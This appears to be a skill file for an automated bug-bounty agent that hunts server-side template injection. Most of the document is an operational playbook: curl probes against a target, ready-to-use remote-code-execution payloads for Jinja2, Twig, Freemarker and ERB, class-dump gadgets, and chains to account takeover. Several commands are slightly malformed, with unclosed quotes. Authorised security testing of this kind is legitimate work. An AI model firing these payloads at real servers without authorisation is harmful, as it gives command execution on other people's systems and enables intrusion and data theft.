---
name: hunt-ssti
description: "Hunt server-side template injection (SSTI) across Jinja2 (Flask/Django), Twig (Symfony), Freemarker (Java), ERB (Rails), Spring, Velocity, Mako, Thymeleaf, Smarty. Detection probes use double-curly and dollar-curly math expressions evaluated server-side. Once an engine is fingerprinted, escalate to RCE via the engine-specific class-walker, callback-registrar, or Execute-utility patterns documented in disclosed reports."
sources: hackerone_public, cve_database, public_research
report_count: 6
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "template engines: Jinja2, Twig, Freemarker, ERB, Spring Thymeleaf, Velocity, Mako, Smarty"
  - "user input rendered in templates: email fields, PDF generators, CMS content, error pages"
  - "arithmetic evaluation: {{7*7}}→49, ${7*7}→49, <%=7*7%>→49, *{7*7}→49"
  - "engine-specific RCE patterns available in target stack"
requires:
  - "web application serves dynamic content via template engines"
  - "endpoints compose user input into template context before render"
  - "server responds with rendered output containing user-supplied expressions"
skip_if:
  - "application uses only static templates or sanitized rendering"
  - "no template engine fingerprints detectable via standard probes"
  - "all template contexts properly escaped/sandboxed"
related_skills:
  hunt-rce: "SSTI provides direct path to RCE on supported stacks"
  hunt-xss: "SSTI can lead to stored XSS when engine sandboxes runtime"
  hunt-ssrf: "Template engines expose URL fetchers before runtime access"

## GRAPH

### 1. FINGERPRINT_ENGINE
type: probe
action: "Send arithmetic probes to identify template engine"
run: |
  curl -s "https://$TARGET/$ENDPOINT?input={{7*7}}" | grep -E "^49$|^49\\s$|^49\\s*$
  curl -s "https://$TARGET/$ENDPOINT?input=${7*7}" | grep -E "^49$|^49\\s$|^49\\s*$
  curl -s "https://$TARGET/$ENDPOINT?input=<%=7*7%>" | grep -E "^49$|^49\\s$|^49\\s*$
  curl -s "https://$TARGET/$ENDPOINT?input=*{7*7}" | grep -E "^49$|^49\\s$|^49\\s*$
pass: "Engine identified by matching arithmetic output (Jinja2/Twig/{{}}, Freemarker/Velocity/${}, ERB/<%= %>, Thymeleaf/*{})" → 2. ESCALATE_RCE
fail: "No arithmetic evaluation or ambiguous output" → 3. ENUMERATE_CLASS
note: "Order: Jinja2 first (most common), then fallback to other syntaxes"

### 2. ESCALATE_RCE
type: exploit
action: "Attempt engine-specific RCE payload"
run: |
  if [[ "$ENGINE" == "jinja2" ]]; then
    curl -s "https://$TARGET/$ENDPOINT?input={{config.__class__.__init__.__globals__['os'].popen('id').read()}}" | grep -E "uid=[0-9]+"
    curl -s -d "input={{config.__class__.__init__.__globals__['os'].popen('id').read()}}" -H "Content-Type: application/x-www-form-urlencoded" "https://$TARGET/$ENDPOINT"
  fi
  if [[ "$ENGINE" == "twig" ]]; then
    curl -s "https://$TARGET/$ENDPOINT?input={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}" | grep -E "uid=[0-9]+"
  fi
  if [[ "$ENGINE" == "freemarker" ]]; then
    curl -s "https://$TARGET/$ENDPOINT?input=<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}" | grep -E "uid=[0-9]+"
  fi
pass: "Command output appears in response (uid=..., gid=...)" → 4. WRITE_FINDING
fail: "RCE payload fails or not applicable" → 5. FALLBACK_ARITHMETIC
note: "Use $TARGET/$ENDPOINT with ?input=... for GET, form body for POST"

### 3. ENUMERATE_CLASS
type: probe
action: "Dump available classes/subclasses for gadget finding"
run: |
  curl -s "https://$TARGET/$ENDPOINT?input={{ [].__class__.__base__.__subclasses__() }}" | head -20
  # Try indexed access when length-constrained
  curl -s "https://$TARGET/$ENDPOINT?input={{ ''.__class__.__mro__[1].__subclasses__()[0]('id',shell=True,stdout=-1).communicate() }}" | head -20
pass: "Class list or command output retrieved" → 2. ESCALATE_RCE
fail: "Class enumeration fails" → 5. FALLBACK_ARITHMETIC
note: "For length-limited fields, use short detection then enumerate index"

### 4. WRITE_FINDING
type: report
severity: High
 title: "SSTI → RCE: $ENGINE command execution on $ENDPOINT"
 evidence:
  - "Command output (uid=..., gid=...) in response or email body"
  - "RCE payload confirmed via $TARGET/$ENDPOINT"
  - "Template engine fingerprinted via arithmetic probe"
note: "Critical when RCE achieved; High when only arithmetic reflection"

### 5. FALLBACK_ARITHMETIC
type: detect
action: "Continue with arithmetic-only testing if RCE fails"
run: |
  curl -s "https://$TARGET/$ENDPOINT?input={{7*'7'}} | grep -E "^7777777$|^7777777\\s$"
  curl -s "https://$TARGET/$ENDPOINT?input={{ '7'|repeat(7) }}" | grep -E "^7777777$|^7777777\\s$"
pass: "Jinja2 string repetition confirms engine" → 2. ESCALATE_RCE
fail: "No evaluation" → 6. NOT_VULNERABLE
note: "Use for length-constrained fields where full RCE won't fit"

### 6. NOT_VULNERABLE
type: report
severity: none
 action: "No SSTI detected after full testing matrix"

## PAYLOADS

### Detection Matrix
`{{7*7}}` → Jinja2/Twig
`${7*7}` → Freemarker/Velocity/Mako
`<%=7*7%>` → ERB
`*{7*7}` → Spring Thymeleaf
`{{7*'7'}}` → Jinja2 (repeat) vs Twig (numeric)

### RCE Matrix
`{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` → Jinja2 RCE
`{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}` → Twig RCE
`<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}` → Freemarker RCE
`<%= `id` %>` → ERB RCE

### Length-Constrained Payloads
`{{ '7'*7 }}` → detection only
`{{ [].__class__.__base__.__subclasses__() }}` → class dump
`{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate() }}` → indexed RCE

## VALIDATION

Before reporting, confirm ALL three:
1. User input is evaluated server-side and reflected in response (arithmetic or command output)
2. Multiple template engine probes produce distinct results identifying the engine
3. RCE payload produces system command output (uid/gid) in response OR valid command execution confirmed via OOB method

False positives:
- Sandboxed environments where only reflection occurs (no runtime access) → downgrade severity
- Read-only template contexts (email subject lines) without command execution capability → Low/Info
- Applications that echo input literally without evaluation → not vulnerable

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| SSTI on email template name | hunt-ato | Silent account takeover via confirmation email RCE |
| SSTI on PDF generator | hunt-rce | Direct OS command execution via document rendering |
| SSTI in web form | hunt-xss | Stored XSS when engine sandboxes but allows script injection |
| SSTI with URL filter | hunt-ssrf | Server-side request forgery before RCE escalation |
| Template engine fingerprint | security-arsenal | Targeted payload selection for maximum impact |

## REFERENCES

- HackerOne public reports demonstrating SSTI → RCE chains
- CVE database entries for template engine vulnerabilities
- PortSwigger SSTI lab documentation for testing methodology
- Template engine official documentation for RCE gadgets (config.__class__, _self.env, Execute utility)
- Research on length-constrained SSTI in production systems
- Chain analysis: SSTI → RCE → Privilege Escalation → ATO